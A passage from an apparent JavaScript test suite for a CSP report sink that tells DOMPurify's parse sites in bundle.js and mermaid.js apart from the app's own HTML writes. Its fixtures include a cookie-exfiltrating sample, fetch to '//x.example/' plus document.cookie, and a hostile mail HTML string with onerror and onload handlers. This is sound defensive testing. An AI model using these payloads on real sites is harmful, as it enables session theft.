  /** [line, column] (1-based, V8's line terminators) of every index in `at` */
  const posOf = (js, at) => { const out = []; let line = 1, start = 0; const re = /\r\n?|[\n\u2028\u2029]/g; for (const p of at) { re.lastIndex = start; for (let m = re.exec(js); m && m.index < p; m = re.exec(js)) { line++; start = m.index + m[0].length; } out.push([line, p - start + 1]); } return out; };
  const allAt = (js, needle, skip = 0) => { const a = []; for (let i = js.indexOf(needle); i >= 0; i = js.indexOf(needle, i + 1)) a.push(i + skip); return a; };
  const builds = {};
  for (const [name, o] of [['release', rel], ['suites', { ...rel, minify: false }]]) {
    const r = await esbuild.build({ ...o, entryPoints: [path.join(REPO, o.entryPoints[0])], outfile: path.join(REPO, o.outfile), absWorkingDir: REPO, sourcemap: 'external', sourcesContent: false, metafile: true, write: false, logLevel: 'silent' });
    const js = Buffer.from(r.outputFiles.find((f) => f.path.endsWith('.js')).contents).toString('utf8');
    const map = JSON.parse(Buffer.from(r.outputFiles.find((f) => f.path.endsWith('.map')).contents).toString('utf8'));
    // EVERY parseFromString call in the bundle, by its text — and what the bundle's symbol map says each one is
    const calls = posOf(js, allAt(js, '.parseFromString(', 1));
    // an app-code position that writes HTML into the live page: file-viewer's markdown (what a handler set by OUR code would be reported at)
    const writes = posOf(js, allAt(js, '.innerHTML', 1));
    // B-7e49: ONE pass over the map's mappings answers both questions (each position's answer is the map's alone, keyed by its
    // own line:column) — two passes a build were 3.2 s of the suite's CPU
    const said = SYM.lookupMany(map, [...calls, ...writes]);
    const is = ([l, c]) => said.get(`${l}:${c}`);
    const purify = calls.filter((p) => is(p) && /node_modules\/dompurify\//.test(is(p).source) && is(p).name === 'parseFromString');
    const sites = C.purifyParseSites(js);
    const others = calls.filter((p) => !purify.includes(p)).map((p) => `${(is(p) || {}).source || '?'}`.replace(/^(\.\.\/)+/, ''));
    ok(calls.length >= 2 && purify.length === 1 && JSON.stringify(sites) === JSON.stringify(purify), `${name} build: the symbol map names ONE of the bundle's ${calls.length} parseFromString calls DOMPurify's (${is(purify[0] || [0, 0]) ? is(purify[0]).source.replace(/^(\.\.\/)+/, '') + ':' + is(purify[0]).line : '?'}) and purifyParseSites finds exactly it, at ${JSON.stringify(sites)} — never ${others.join(', ')}`, { calls, purify, sites, others });
    const own = said;
    const appWrite = writes.find(([l, c]) => { const p = own.get(`${l}:${c}`); return p && /src\/lib\/file-viewer\.js$/.test(p.source); });
    builds[name] = { js, site: sites[0], appWrite, inputs: Object.keys(r.metafile.inputs) };
  }
  ok(gateOf(builds.suites.site) && builds.suites.site[1] === 35 && verdictOf(/^ +doc\d* = new DOMParser\d*\(\)\.$/.test(builds.suites.js.split('\n')[builds.suites.site[0] - 1].slice(0, 34))), 'the suites\' build spells the parse as Chrome 156 named it on the runner (bundle.js L:35 — measured 127564:35, the `parseFromString` of `doc = new DOMParser().parseFromString(…)`)', builds.suites.site);
  {
    const src = readRepo('src/app-csp.js');
    const sig = /^const PURIFY_PARSE = \/.*\/;$/m;
    ok(verdictOf(sig.test(src)), 'the mutant anchor (the parse signature, PURIFY_PARSE) is in src/app-csp.js');
    const M = load(path.join(REPO, 'src/app-csp.js'), editAnchor(src, sig, 'const PURIFY_PARSE = /^parseFromString\\(/;', "src/app-csp.js"));
    const loose = M.purifyParseSites(builds.release.js);
    ok(loose.length > 1, `MUTANT (the signature cut to the call alone) ⇒ RED: ${loose.length} sites — the docx viewer's parse would be called the sanitizer's`, loose);
  }
  // THE REPORTS — the shape Chrome 156 posts (report-uri, application/csp-report), at the build the page loaded
  const PUB = path.join(ROOT, 'sanitizer', 'public'); fs.mkdirSync(PUB, { recursive: true });
  const BUNDLE = path.join(PUB, 'bundle.js');
  fs.writeFileSync(BUNDLE, builds.suites.js);
  const V = String(Math.floor(fs.statSync(BUNDLE).mtimeMs));
  const ORIGIN = 'http://127.0.0.1:1';
  const handler = (sample, [line, column], o = {}) => ({ 'csp-report': { 'document-uri': `${ORIGIN}/`, referrer: '', 'violated-directive': 'script-src-attr', 'effective-directive': 'script-src-attr', 'original-policy': POLICY, disposition: 'report', 'blocked-uri': 'inline', 'line-number': line, 'column-number': column, 'source-file': `${ORIGIN}/bundle.js?v=${V}`, 'status-code': 200, 'script-sample': sample, ...o } });
  const MD = handler('window.__pwned=14', builds.suites.site);                 // a peer's hostile .md (⑭ — the measured report)
  const CHAT = handler('fetch(\'//x.example/\'+document.cookie)', builds.suites.site); // an agent's markdown in the chat — the same one parse
  const CONTROL = handler('window.__pwned=14', builds.suites.appWrite);        // the SAME attribute set by OUR code (file-viewer's innerHTML)
  const [md] = C.reportsOf(JSON.stringify(MD), { site: true }), [ctl] = C.reportsOf(JSON.stringify(CONTROL), { site: true });
  ok(gateOf(md) && gateOf(md.site) && md.site.script === '/bundle.js' && md.site.v === V && md.site.line === builds.suites.site[0] && md.site.column === builds.suites.site[1] && !('sample' in md) && gateOf(ctl) && verdictOf(ctl.site), 'reportOf(…, { site: true }) keeps WHERE a candidate was set (the build, line, column — numbers) and still no sample', md);
  const siteless = [
    ['no sample (not a handler\'s code)', handler('', builds.suites.site)],
    ['another origin\'s bundle.js', handler('window.__pwned=14', builds.suites.site, { 'source-file': `http://evil.example/bundle.js?v=${V}` })],
    ['another script of this origin', handler('window.__pwned=14', builds.suites.site, { 'source-file': `${ORIGIN}/design-viewer.js?v=${V}` })],
    ['an inline script (script-src-elem)', handler('window.__pwned=14', builds.suites.site, { 'effective-directive': 'script-src-elem', 'violated-directive': 'script-src-elem' })],
    ['a frame the page made (document about)', handler('window.__pwned=14', builds.suites.site, { 'document-uri': 'about' })],
  ];
  for (const [why, r] of siteless) { const [x] = C.reportsOf(JSON.stringify(r), { site: true }); ok(gateOf(x) && !x.site, `not a candidate: ${why}`, x); }
  // a MAIL: its body reaches the frame's DOMPurify only through mail-frame step 1, the allowlist re-serializer — no handler
  // survives it, so the mail frame's parse never sets one (measured: 0 reports on Chrome 156); were one to reach it, it is
  // the same parse site (ONE DOMPurify in the bundle — the symbol map above), so the same kind
  const HOSTILE_MAIL = '<p>Invoice</p><img src=x onerror="window.__mail=1"><a href="https://x.example/" onclick="window.__mail=2">pay</a><div ONMOUSEOVER=window.__mail=3>y</div><svg onload=window.__mail=4></svg>';
  const step1 = MF.sanitizeMailHtml(HOSTILE_MAIL, {});
  ok(gateOf(step1.ok) && !/\son[a-z]+\s*=/i.test(step1.html) && !step1.html.includes('__mail'), 'a hostile MAIL: mail-frame step 1 drops every handler before DOMPurify ever parses it (no report can come from the mail frame)', step1.html);
  // THROUGH THE SINK: a hub's own data/ (no sample kept — the kind is judged, the sample never written) and a suite's file
  const DH = path.join(ROOT, 'sanitizer', 'hub', 'data'); fs.mkdirSync(DH, { recursive: true });
  const FH = path.join(DH, SINK.FILE);
  {
    const H = await hub({ dir: DH, publicDir: PUB });
    const a = await post(H, MD);
    const l1 = linesOf(FH);
    ok(a.status === 204 && l1.length === 1 && l1[0].kind === C.KIND_SANITIZER && !('site' in l1[0]) && !('sample' in l1[0]) && !fs.readFileSync(FH, 'utf8').includes('__pwned') && H.added.length === 0, 'the hostile .md\'s report (the sanitizer\'s parse) ⇒ ONE line of kind `sanitizer-parse` and NO For-you notice; the sample judged it and was never written', { l1, notices: H.added });
    await post(H, CHAT);
    ok(linesOf(FH).length === 1 && H.added.length === 0, 'an agent\'s hostile markdown in the chat — the same parse, another handler ⇒ the same line (a hub keeps no sample), still no notice', linesOf(FH));
    const sum1 = H.sink.summary();
    ok(sum1.sanitizer.lines === 1 && sum1.sanitizer.reports === 2 && sum1.app.lines === 0 && sum1.app.reports === 0 && sum1.noticed === 0, 'the count: the sanitizer\'s own (1 line, 2 reports) — never the app page\'s, the count that says whether the policy is complete', sum1);
    const c = await post(H, CONTROL);
    const l2 = linesOf(FH);
    ok(c.status === 204 && l2.length === 2 && !l2[1].kind && l2[1].noticed === true && H.added.length === 1 && verdictOf(/would block script-src-attr: inline/.test(H.added[0].text)), 'CONTROL: the same attribute set by OUR code (file-viewer\'s innerHTML, the same sample) ⇒ a line of the app page and its ONE For-you notice', { l2, notices: H.added.map((x) => x.text) });
    const st = H.sink.stats();
    ok(st.sanitizer === 2 && H.sink.summary().app.lines === 1, 'stats: two reports judged the sanitizer\'s; the control counts on the app page', st);
    await H.close();
    const H2 = await hub({ dir: DH, publicDir: PUB });
    const s2 = H2.sink.summary();
    ok(s2.sanitizer.lines === 1 && s2.app.lines === 1 && H2.added.length === 0, 'a RESTART reads each line\'s kind back: 1 sanitizer line, 1 app line', s2);
    await H2.close();
  }
  {
    const DB = path.join(ROOT, 'sanitizer', 'build', 'data'); fs.mkdirSync(DB, { recursive: true });
    const H = await hub({ dir: DB, publicDir: PUB });
    await post(H, handler('window.__pwned=14', builds.suites.site, { 'source-file': `${ORIGIN}/bundle.js?v=1` }));
    const l = linesOf(path.join(DB, SINK.FILE));
    ok(l.length === 1 && !l[0].kind && H.added.length === 1 && H.sink.stats().otherBuild === 1, 'a page on ANOTHER build (its ?v= is not the bundle on disk) is not read — the report keeps its notice', { l, st: H.sink.stats() });
    await H.close();
    const DN = path.join(ROOT, 'sanitizer', 'nobundle', 'data'); fs.mkdirSync(DN, { recursive: true });
    const HN = await hub({ dir: DN, publicDir: path.join(ROOT, 'sanitizer', 'none') });
    await post(HN, MD);
    ok(linesOf(path.join(DN, SINK.FILE)).length === 1 && HN.added.length === 1, 'no bundle on disk ⇒ the report is what it always was (a line + its notice)', HN.added);
    await HN.close();
  }
  {
    const DS = path.join(ROOT, 'sanitizer', 'suite', 'data'); fs.mkdirSync(DS, { recursive: true });
    const SF = path.join(ROOT, 'sanitizer', 'suite', 'csp-reports.jsonl');
    const H = await hub({ dir: DS, file: SF, publicDir: PUB });
    await post(H, MD);
    const l = linesOf(SF);
    ok(l.length === 1 && l[0].kind === C.KIND_SANITIZER && l[0].sample === 'window.__pwned=14' && H.added.length === 0, 'a chrome suite\'s file: the line keeps its sample AND its kind (the teardown prints it, never fails on it — ⑥c)', l);
    await H.close();
  }
  // the release build on disk (what a hub serves): the site there is the release's own
  {
    fs.writeFileSync(BUNDLE, builds.release.js);
    const V2 = String(Math.floor(fs.statSync(BUNDLE).mtimeMs));
    const DR = path.join(ROOT, 'sanitizer', 'release', 'data'); fs.mkdirSync(DR, { recursive: true });
    const H = await hub({ dir: DR, publicDir: PUB });
    await post(H, handler('window.__pwned=14', builds.release.site, { 'source-file': `${ORIGIN}/bundle.js?v=${V2}` }));
    await post(H, handler('window.__pwned=14', builds.suites.site, { 'source-file': `${ORIGIN}/bundle.js?v=${V2}` }));
    const l = linesOf(path.join(DR, SINK.FILE));
    ok(l.length === 2 && l[0].kind === C.KIND_SANITIZER && !l[1].kind && H.added.length === 1, `the release build (${builds.release.site.join(':')}): its own parse site is the sanitizer's; the suites' position on it is not (a notice)`, l);
    await H.close();
  }
  /** a position on the parse site's OWN line, another column — DOMPurify's nearest own write there (innerHTML /
   *  setAttribute), else the next column: what a judge comparing the line alone would call the sanitizer's */
  const sameLine = (js, [l0, c0]) => {
    const re = /\r\n?|[\n\u2028\u2029]/g; let start = 0;
    for (let l = 1; l < l0; l++) { const m = re.exec(js); if (!m) break; start = m.index + m[0].length; }
    re.lastIndex = start; const end = re.exec(js), line = js.slice(start, end ? end.index : js.length);
    const cols = [...allAt(line, '.innerHTML', 1), ...allAt(line, '.setAttribute(', 1)].map((i) => i + 1).filter((c) => c !== c0);
    cols.sort((a, b) => Math.abs(a - c0) - Math.abs(b - c0));
    return [l0, cols.length ? cols[0] : c0 + 1];
  };
  // THE COLUMN (lane csp-mermaid-sites r2 — every control above sits on ANOTHER line, so a judge comparing the line alone
  // passed them all): the same handler at the parse site's own line, another column ⇒ the app's line and its notice
  {
    const V3 = String(Math.floor(fs.statSync(BUNDLE).mtimeMs)), at = sameLine(builds.release.js, builds.release.site);
    const DL = path.join(ROOT, 'sanitizer', 'column', 'data'); fs.mkdirSync(DL, { recursive: true });
    const H = await hub({ dir: DL, publicDir: PUB });
    await post(H, handler('window.__pwned=14', at, { 'source-file': `${ORIGIN}/bundle.js?v=${V3}` }));
    const l = linesOf(path.join(DL, SINK.FILE));
    ok(at[0] === builds.release.site[0] && at[1] !== builds.release.site[1] && l.length === 1 && !l[0].kind && l[0].noticed === true && H.added.length === 1, `CONTROL — the release bundle's parse LINE at another column (${at.join(':')}, the site ${builds.release.site.join(':')}) ⇒ the app's line and its notice`, { at, l });
    await H.close();
  }

  // ── ③e EVERY SANITIZER THE APP SHIPS (lane csp-mermaid-sites) ──
  // The diagram library bundles its OWN DOMPurify (public/mermaid.js — src/lib/mermaid-render.js imports it lazily, stamped
  // `?v=` like the bundle): on Chrome 156 test-chat-mermaid-chrome ⑦'s probe label «<img src=x onerror=window.__pwned=1>»
  // was reported at mermaid.js 2:10038 (lane ci-mirror-hygiene, the runner) = purifyParseSites over the built file — and
  // filed a For-you notice, because the judge read /bundle.js only. The table (app-csp PARSE_SCRIPTS) is pinned on EVERY
  // script the build serves, each built here in memory — never a line:column written down (a rebuild moves it).
  console.log('③e every script the app serves with a DOMPurify is in the judge\'s table (app-csp PARSE_SCRIPTS) — mermaid.js\'s own parse is the sanitizer\'s; its other lines, and another script\'s site, are the app\'s');
  {
    const steps = (({ scripts: s }) => [s['build:bundles'], s.build].filter(Boolean).join(' && '))(JSON.parse(readRepo('package.json'))).split('&&').map((x) => x.trim());   // B-c27e: build = build:bundles + the checks
    /** an esbuild CLI step → API options; a flag the census does not know throws (a silent difference would read other bytes) */
    const optsOf = (step) => {
      const a = step.split(/\s+/), o = { entryPoints: [a[1]], loader: {} };
      for (const f of a.slice(2)) {
        if (f === '--bundle') o.bundle = true;
        else if (f === '--minify') o.minify = true;
        else if (/^--(outfile|format|platform|target)=/.test(f)) { const [k, v] = f.slice(2).split('='); o[k] = v; }
        else if (f.startsWith('--loader:')) { const [ext, l] = f.slice('--loader:'.length).split('='); o.loader[ext] = l; }
        else if (!f.startsWith('--log-level=')) throw new Error(`package.json build: an esbuild flag this census does not know: ${f}`);
      }
      return o;
    };
    const DOMPURIFY = /node_modules\/dompurify\//;
    // every esbuild step at once (esbuild's own service builds them while the noVNC step below holds this thread)
    const esSteps = steps.filter((x) => /^esbuild /.test(x)).map((step) => ({ step, o: optsOf(step) }));
    const pending = esSteps.map(({ o }) => (o.entryPoints[0] === rel.entryPoints[0] ? null // the client: ③d's release build
      : esbuild.build({ ...o, entryPoints: [path.join(REPO, o.entryPoints[0])], outfile: path.join(REPO, o.outfile), absWorkingDir: REPO, sourcemap: 'external', sourcesContent: false, metafile: true, write: false, logLevel: 'silent' })));
    // the one served script no esbuild CLI step makes: noVNC (scripts/build-novnc.mjs — patched in its own esbuild call)
    ok(verdictOf(steps.includes('node scripts/build-novnc.mjs')), 'the build\'s other served script is scripts/build-novnc.mjs (public/novnc.js)', steps);
    const novncOut = path.join(ROOT, 'census', 'novnc.js'); fs.mkdirSync(path.dirname(novncOut), { recursive: true });
    const nb = spawnSync(process.execPath, [path.join(REPO, 'scripts/build-novnc.mjs'), novncOut], { cwd: REPO, encoding: 'utf8' });
    ok(nb.status === 0 && verdictOf(fs.existsSync(novncOut)), 'scripts/build-novnc.mjs built public/novnc.js\'s bytes into the scratch dir', (nb.stderr || '').slice(0, 400));
    const rows = []; // { served, dompurify (null: no metafile), sites, js, map }
    for (const [i, { step, o }] of esSteps.entries()) {
      ok(verdictOf(/^public\/[\w.-]+\.js$/.test(o.outfile || '')), `the build step ${o.entryPoints[0]} writes a served script (${o.outfile})`, step);
      const served = '/' + String(o.outfile).slice('public/'.length);
      if (!pending[i]) {
        ok(JSON.stringify(SYM.flagsOf(o)) === JSON.stringify(SYM.flagsOf(rel)), 'the census reads the client step as ③d\'s release build', step);
        rows.push({ served, dompurify: builds.release.inputs.some((k) => DOMPURIFY.test(k)), sites: C.purifyParseSites(builds.release.js), js: builds.release.js, map: null });
        continue;
      }
      const r = await pending[i];
      const js = Buffer.from(r.outputFiles.find((f) => f.path.endsWith('.js')).contents).toString('utf8');
      const map = JSON.parse(Buffer.from(r.outputFiles.find((f) => f.path.endsWith('.map')).contents).toString('utf8'));
      rows.push({ served, dompurify: Object.keys(r.metafile.inputs).some((k) => DOMPURIFY.test(k)), sites: C.purifyParseSites(js), js, map });
    }
    rows.push({ served: '/novnc.js', dompurify: null, sites: fs.existsSync(novncOut) ? C.purifyParseSites(fs.readFileSync(novncOut, 'utf8')) : [], js: '', map: null });
    const carry = rows.filter((x) => x.sites.length).map((x) => x.served).sort();
    const odd = rows.filter((x) => (x.dompurify === null ? x.sites.length !== 0 : x.sites.length !== (x.dompurify ? 1 : 0)));
    ok(rows.length >= 5 && !odd.length, `every script the build serves, read: ${rows.map((x) => `${x.served} ${x.sites.length ? JSON.stringify(x.sites) : '—'}`).join(' · ')} — a build that carries the dompurify package has exactly ONE parse site, one without has none`, odd.map((x) => ({ served: x.served, dompurify: x.dompurify, sites: x.sites })));
    /** what a table gets wrong against the census: a script with a parse site missing from it, a row with none */
    const tableFails = (table) => [...carry.filter((x) => !table.includes(x)).map((x) => `${x} embeds a DOMPurify and is NOT in the table`), ...table.filter((x) => !carry.includes(x)).map((x) => `${x} is in the table and its build has no DOMPurify parse`)];
    const TABLE = C.PARSE_SCRIPTS || [];
    ok(gateOf(Object.isFrozen(C.PARSE_SCRIPTS)) && tableFails(TABLE).length === 0 && gateOf(carry.includes('/bundle.js')) && verdictOf(carry.includes('/mermaid.js')), `THE TABLE (app-csp PARSE_SCRIPTS ${JSON.stringify(C.PARSE_SCRIPTS)}) = the served scripts whose build carries a DOMPurify: ${carry.join(', ')}`, tableFails(TABLE));
    // mermaid.js's site, pinned on ITS symbol map (as ③d pins the bundle's): every parseFromString call in it, named
    const mer = rows.find((x) => x.served === '/mermaid.js');
    const mCalls = posOf(mer.js, allAt(mer.js, '.parseFromString(', 1));
    const mSaid = SYM.lookupMany(mer.map, mCalls);
    const mIs = ([l, c]) => mSaid.get(`${l}:${c}`);
    const mPurify = mCalls.filter((x) => mIs(x) && DOMPURIFY.test(mIs(x).source) && mIs(x).name === 'parseFromString');
    ok(mPurify.length === 1 && JSON.stringify(mer.sites) === JSON.stringify(mPurify), `mermaid.js: its symbol map names DOMPurify's parse (${mPurify[0] && mIs(mPurify[0]) ? mIs(mPurify[0]).source.replace(/^(\.\.\/)+/, '').replace(/^.*node_modules\//, 'node_modules/') + ':' + mIs(mPurify[0]).line : '?'}) among its ${mCalls.length} parseFromString call(s), and purifyParseSites finds exactly it, at ${JSON.stringify(mer.sites)}`, { mCalls, mPurify, sites: mer.sites });

    // THROUGH THE SINK: public/ holds the bundle (the release build, ③d's last step) and mermaid.js, each its own stamp
    const MJS = path.join(PUB, 'mermaid.js');
    fs.writeFileSync(MJS, mer.js);
    const tB = fs.statSync(BUNDLE).mtime, tM = new Date(tB.getTime() - 3600e3);
    fs.utimesSync(MJS, tM, tM); // an hour older than the bundle: the two `?v=` differ
    const VB = String(Math.floor(fs.statSync(BUNDLE).mtimeMs)), VM = String(Math.floor(fs.statSync(MJS).mtimeMs));
    const mSite = mer.sites[0], bSite = builds.release.site;
    const from = (script, v) => ({ 'source-file': `${ORIGIN}${script}?v=${v}` });
    const LABEL = 'window.__pwned=1'; // the handler of test-chat-mermaid-chrome ⑦'s probe label
    // a handler mermaid's OWN code would set elsewhere: one of its innerHTML writes, on another line than the parse
    const mOther = posOf(mer.js, allAt(mer.js, '.innerHTML', 1)).find(([l]) => l !== mSite[0]);
    const mSame = sameLine(mer.js, mSite); // …and on the parse's own line, another column (r2)
    const PROBE = handler(LABEL, mSite, from('/mermaid.js', VM));
    const [pr] = C.reportsOf(JSON.stringify(PROBE), { site: true });
    ok(VB !== VM && gateOf(mOther) && gateOf(pr) && gateOf(pr.site) && pr.site.script === '/mermaid.js' && pr.site.v === VM && pr.site.line === mSite[0] && pr.site.column === mSite[1] && !('sample' in pr), 'reportOf(…, { site: true }) names WHICH script set it — /mermaid.js, its own ?v= (not the bundle\'s), line, column — and still no sample', { pr, VB, VM, mOther });
    let n = 0;
    const judge = async (body, o = {}) => {
      const D = path.join(ROOT, 'mermaid', String(++n), 'data'); fs.mkdirSync(D, { recursive: true });
      const H = await hub({ dir: D, publicDir: PUB, ...o });
      const a = await post(H, body);
      const out = { status: a.status, lines: linesOf(path.join(D, SINK.FILE)), notices: H.added.map((x) => x.text), stats: H.sink.stats(), summary: H.sink.summary() };
      await H.close();
      return out;
    };
    const SANITIZER = (j) => j.status === 204 && j.lines.length === 1 && j.lines[0].kind === C.KIND_SANITIZER && !j.lines[0].noticed && !j.notices.length && j.summary.sanitizer.lines === 1 && j.summary.app.lines === 0;
    const APP = (j) => j.status === 204 && j.lines.length === 1 && !j.lines[0].kind && j.lines[0].noticed === true && j.notices.length === 1 && /would block script-src-attr: inline/.test(j.notices[0]) && j.summary.app.lines === 1 && j.summary.sanitizer.lines === 0;
    const CASES = [
      ['the hostile diagram label\'s report AT mermaid.js\'s own parse site ⇒ the SANITIZER\'s: one `sanitizer-parse` line, NO For-you notice, counted apart', PROBE, SANITIZER],
      ['CONTROL — the same directive and handler from mermaid.js at ANOTHER line (one of its own innerHTML writes) ⇒ the app\'s: a line and its For-you notice', handler(LABEL, mOther, from('/mermaid.js', VM)), APP],
      [`CONTROL — the same directive and handler from mermaid.js at the parse site's own LINE, another column (${mSame.join(':')}, the site ${mSite.join(':')}) ⇒ the app's: a line and its For-you notice`, handler(LABEL, mSame, from('/mermaid.js', VM)), (j) => mSame[0] === mSite[0] && mSame[1] !== mSite[1] && APP(j)],
      ['mermaid.js on ANOTHER build (its ?v= is not the file on disk) ⇒ not read: the notice', handler(LABEL, mSite, from('/mermaid.js', '1')), (j) => APP(j) && j.stats.otherBuild === 1],
      ['mermaid.js stamped with the BUNDLE\'s ?v= ⇒ another build of mermaid.js (each script by its own stamp): the notice', handler(LABEL, mSite, from('/mermaid.js', VB)), (j) => APP(j) && j.stats.otherBuild === 1],
      ['the bundle\'s parse site named in mermaid.js ⇒ not mermaid\'s (each script its own sites, never a union): the notice', handler(LABEL, bSite, from('/mermaid.js', VM)), APP],
      ['mermaid.js\'s parse site named in the bundle ⇒ not the bundle\'s: the notice', handler(LABEL, mSite, from('/bundle.js', VB)), APP],
      ['the bundle\'s own parse site beside mermaid.js on disk ⇒ still the sanitizer\'s', handler(LABEL, bSite, from('/bundle.js', VB)), SANITIZER],
    ];
    // a STALE TAB (r2): its /mermaid.js address was stamped when its page loaded; the file on disk is newer — the import is
    // redirected to the file's own stamp (static-public ownStamp), the address a report then names ⇒ the sanitizer's
    const SP = require(path.join(REPO, 'src/server/static-public.js'));
    const to = typeof SP.ownStamp === 'function' ? SP.ownStamp(PUB, { method: 'GET', path: '/mermaid.js', query: { v: '1' } }) : null;
    CASES.push([`a stale tab's import of /mermaid.js?v=1 is redirected to the file's own stamp (${to}) — the stamp the sink reads — and the report from there ⇒ the sanitizer's`, handler(LABEL, mSite, { 'source-file': `${ORIGIN}${to}` }), (j) => to === `/mermaid.js?v=${VM}` && SANITIZER(j)]);
    // the shape Chrome 156 posts (measured, r2 — repro/r2/redirect-probe.mjs under the app's own policy): source-file with
    // NO query, for a classic script, a module and a redirected module alike ⇒ no stamp to read: the file on disk is judged
    CASES.push(['the report as Chrome 156 posts it — source-file /mermaid.js with no ?v= (Chrome drops the query) ⇒ judged against the file on disk: the sanitizer\'s', handler(LABEL, mSite, { 'source-file': `${ORIGIN}/mermaid.js` }), SANITIZER]);
    for (const [why, body, want] of CASES) { const j = await judge(body); ok(verdictOf(want(j)), why, j); }
    {
      // no mermaid.js on disk (a public/ with the bundle only): its report keeps the notice, the bundle's is still judged
      const P2 = path.join(ROOT, 'mermaid', 'bundle-only', 'public'); fs.mkdirSync(P2, { recursive: true });
      fs.copyFileSync(BUNDLE, path.join(P2, 'bundle.js'));
      const VB2 = String(Math.floor(fs.statSync(path.join(P2, 'bundle.js')).mtimeMs));
      const a = await judge(PROBE, { publicDir: P2 }), b = await judge(handler(LABEL, bSite, from('/bundle.js', VB2)), { publicDir: P2 });
      ok(gateOf(APP(a)) && verdictOf(SANITIZER(b)), 'no mermaid.js on disk ⇒ its report is what it always was (a line + its notice); the bundle beside it is still judged', { a, b });
    }
    {
      // THE PER-SCRIPT CACHE (r2 — each case above is a fresh hub, the two stamps an hour apart, so ONE slot keyed by the
      // stamp alone passed them all): both scripts at the SAME stamp, through ONE sink, in turn — each by its own sites
      const P3 = path.join(ROOT, 'mermaid', 'same-stamp', 'public'); fs.mkdirSync(P3, { recursive: true });
      const b3 = path.join(P3, 'bundle.js'), m3 = path.join(P3, 'mermaid.js');
      fs.copyFileSync(BUNDLE, b3); fs.copyFileSync(MJS, m3);
      const tS = new Date(Math.floor(Date.now() / 1000) * 1000); fs.utimesSync(b3, tS, tS); fs.utimesSync(m3, tS, tS);
      const VS = String(Math.floor(fs.statSync(b3).mtimeMs));
      const D = path.join(ROOT, 'mermaid', 'same-stamp', 'data'); fs.mkdirSync(D, { recursive: true });
      const H = await hub({ dir: D, publicDir: P3 });
      const seq = [['mermaid.js\'s parse', mSite, '/mermaid.js', 'S'], ['the bundle\'s parse', bSite, '/bundle.js', 'S'], ['mermaid.js\'s site named in the bundle', mSite, '/bundle.js', 'A'], ['the bundle\'s site named in mermaid.js', bSite, '/mermaid.js', 'A'], ['mermaid.js\'s parse again', mSite, '/mermaid.js', 'S']];
      let got = '';
      for (const [, at, script] of seq) { const s0 = H.sink.stats().sanitizer; await post(H, handler(LABEL, at, from(script, VS))); got += H.sink.stats().sanitizer > s0 ? 'S' : 'A'; }
      const want = seq.map((x) => x[3]).join('');
      ok(String(Math.floor(fs.statSync(m3).mtimeMs)) === VS && got === want && H.added.length === 1, `both scripts at ONE stamp (?v=${VS}) through ONE sink: ${seq.map((x, i) => `${x[0]} ⇒ ${got[i] === 'S' ? 'the sanitizer\'s' : 'the app\'s'}`).join(' · ')} — each script by its own sites (one entry per script, never per stamp)`, { got, want, notices: H.added.length });
      await H.close();
    }
    {
      // THE PLANTED REMOVAL: /mermaid.js cut from the table ⇒ the census names it, and behind the REAL sink's code the
      // hostile diagram's report files the For-you notice again
      const src = readRepo('src/app-csp.js'), row = "const PARSE_SCRIPTS = Object.freeze(['/bundle.js', '/mermaid.js']);";
      ok(src.split(row).length === 2, 'the mutant anchor (the table\'s one row) is in src/app-csp.js');
      const MD = path.join(ROOT, 'mutant-table', 'src'); fs.mkdirSync(path.join(MD, 'server'), { recursive: true });
      fs.writeFileSync(path.join(MD, 'app-csp.js'), editAnchor(src, row, "const PARSE_SCRIPTS = Object.freeze(['/bundle.js']);", "src/app-csp.js"));
      fs.copyFileSync(path.join(REPO, 'src/fd-close.js'), path.join(MD, 'fd-close.js'));   // B-574d: the sink's require('../fd-close.js') (its synced rewrite) beside the mutant table
      for (const n of ['device-audit.js', 'store-writer.js']) fs.writeFileSync(path.join(MD, n), `module.exports = require(${JSON.stringify(path.join(REPO, 'src', n))});\n`);   // B-574d: its lines' appender and the process's one writer: the real ones
      const M = require(path.join(MD, 'app-csp.js'));
      const cut = tableFails(M.PARSE_SCRIPTS);
      ok(cut.length === 1 && cut[0] === '/mermaid.js embeds a DOMPurify and is NOT in the table', `MUTANT (/mermaid.js cut from the table) ⇒ RED by name: «${cut.join('; ')}»`, cut);
      const MS = load(path.join(MD, 'server', 'csp-reports.js'), readRepo('src/server/csp-reports.js')); // its require('../app-csp.js') = the mutant
      const j = await judge(PROBE, { sinkModule: MS });
      ok(verdictOf(APP(j)), 'MUTANT (/mermaid.js cut from the table) ⇒ RED: behind the real sink\'s code the hostile diagram\'s report files a For-you notice again', j);
    }
    {
      // A HUB THAT MET THE BUG (r2 — the upgrade): .351–.361's judge (the table without /mermaid.js — the planted removal's
      // sink above) took the probe as the app page's: its line `noticed`, its notice open in the REAL For-you store; the
      // first boot of this judge over the same data/ re-judges it — the line the sanitizer's, the notice closed, said ONCE
      const { UserTodoManager } = require(path.join(REPO, 'src/user-todos.js'));
      const UH = path.join(ROOT, 'upgrade'), DU = path.join(UH, 'data'); fs.mkdirSync(DU, { recursive: true });
      const FU = path.join(DU, SINK.FILE);
      const store = new UserTodoManager({ dataDir: DU, expirySweepMs: 0 });
      const openOf = (st) => st.idsWhere((i) => i.sessionKey === SINK.NOTICE_KEY && i.status === 'open').length;
      const OLD = load(path.join(ROOT, 'mutant-table', 'src', 'server', 'csp-reports.js'), readRepo('src/server/csp-reports.js'));
      const H0 = await hub({ dir: DU, publicDir: PUB, getUserTodos: () => store, sinkModule: OLD });
      await post(H0, PROBE); await post(H0, handler(LABEL, mOther, from('/mermaid.js', VM)));
      await H0.close();
      const was = linesOf(FU);
      ok(was.length === 2 && gateOf(was.every((l) => !l.kind)) && was[0].noticed === true && !was[1].noticed && openOf(store) === 1, 'the hub on the OLD judge: the probe\'s line the app page\'s, noticed, its notice open in For you (and an app line on another line of mermaid.js)', { was, open: openOf(store) });
      ok(Object.keys(was[0]).join() === 'at,directive,blocked,source,line,column,document,disposition,noticed', 'the old judge\'s line has the fields 2.369.361\'s shipped sink wrote, in its order (r3: measured on 5055b9ad6\'s own sink + store)', Object.keys(was[0]));
      store.stop(); // its debounced write flushed: what a hub on .361 left in data/
      const homes = {};
      for (const n of ['mutant', 'null', 'throw', 'mutnull', 'stuck', 'synced', 'syncfail', 'nosync', 'release', 'renfail', 'bound', 'boundfail', 'boundred', 'settle', 'settlered']) { homes[n] = path.join(ROOT, 'upgrade-' + n); fs.cpSync(UH, homes[n], { recursive: true }); }
      // THE BOOT AS server.js DOES IT (r3 — nothing else starts the re-judge): server.js's OWN sink line (⑤), verbatim, its
      // For-you store made after it as server.js's top-level `const userTodos` is (the getter reads it at the boot's next
